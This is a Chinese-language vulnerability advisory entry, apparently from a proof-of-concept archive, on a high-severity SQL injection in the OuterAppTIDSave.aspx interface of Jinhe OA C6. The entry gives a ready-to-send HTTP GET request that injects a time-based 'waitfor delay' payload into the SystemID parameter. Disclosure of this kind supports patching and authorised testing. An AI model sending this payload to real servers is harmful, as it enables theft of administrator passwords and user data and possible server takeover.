---
title: 金和OA C6 OuterAppTIDSave.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA C6
published: '2025-10-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10275.html
biupoc_url: https://poc.biu.life/ti/epN-WR2Uq8brZdcePCZYmmOnAtyD5rSb9GvPsJBpRzaEUz6AYnea2GY78AjKcl10iSPjNlGXyXHky45VcD0P675OdRHGhZJIZA
references:
- https://mrxn.net/jswz/jhsoft-OuterAppTIDSave-sqli.html
- https://www.cnblogs.com/hacktwohub/p/19876624
- https://cn-sec.com/archives/4846011.html
- https://www.gm7.org/archives/23966
- https://ddpoc.com/DVB-2025-10275.html
- https://zone.ci/secarticles/wx/479752.html
- https://www.oscs1024.com/hd/MPS-x1ey-jrt4
---

# 金和OA C6 OuterAppTIDSave.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/epN-WR2Uq8brZdcePCZYmmOnAtyD5rSb9GvPsJBpRzaEUz6AYnea2GY78AjKcl10iSPjNlGXyXHky45VcD0P675OdRHGhZJIZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA C6
- **收录日期**：2025-10-20
- **PoC 状态**：Public

## 描述

金和OA C6 OuterAppTIDSave.aspx接口处存在SQL注入漏洞，攻击者除了可以利用SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /c6/Jhsoft.Web.AddMenu/OuterAppTIDSave.aspx/?SystemID=1'waitfor%20delay'0:0:0'--&OuterAppTID=1&AppTID=1 HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate, zstd
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10_6_9) AppleWebKit/534.0 (KHTML, like Gecko) Chrome/43.0.802.0 Safari/534.0
```

独立文件：[`pocs/2025/2025_金和oa-c6-outerapptidsave-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-c6-outerapptidsave-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10275.html
- https://mrxn.net/jswz/jhsoft-OuterAppTIDSave-sqli.html
- https://www.cnblogs.com/hacktwohub/p/19876624
- https://cn-sec.com/archives/4846011.html
- https://www.gm7.org/archives/23966
- https://ddpoc.com/DVB-2025-10275.html
- https://zone.ci/secarticles/wx/479752.html
- https://www.oscs1024.com/hd/MPS-x1ey-jrt4
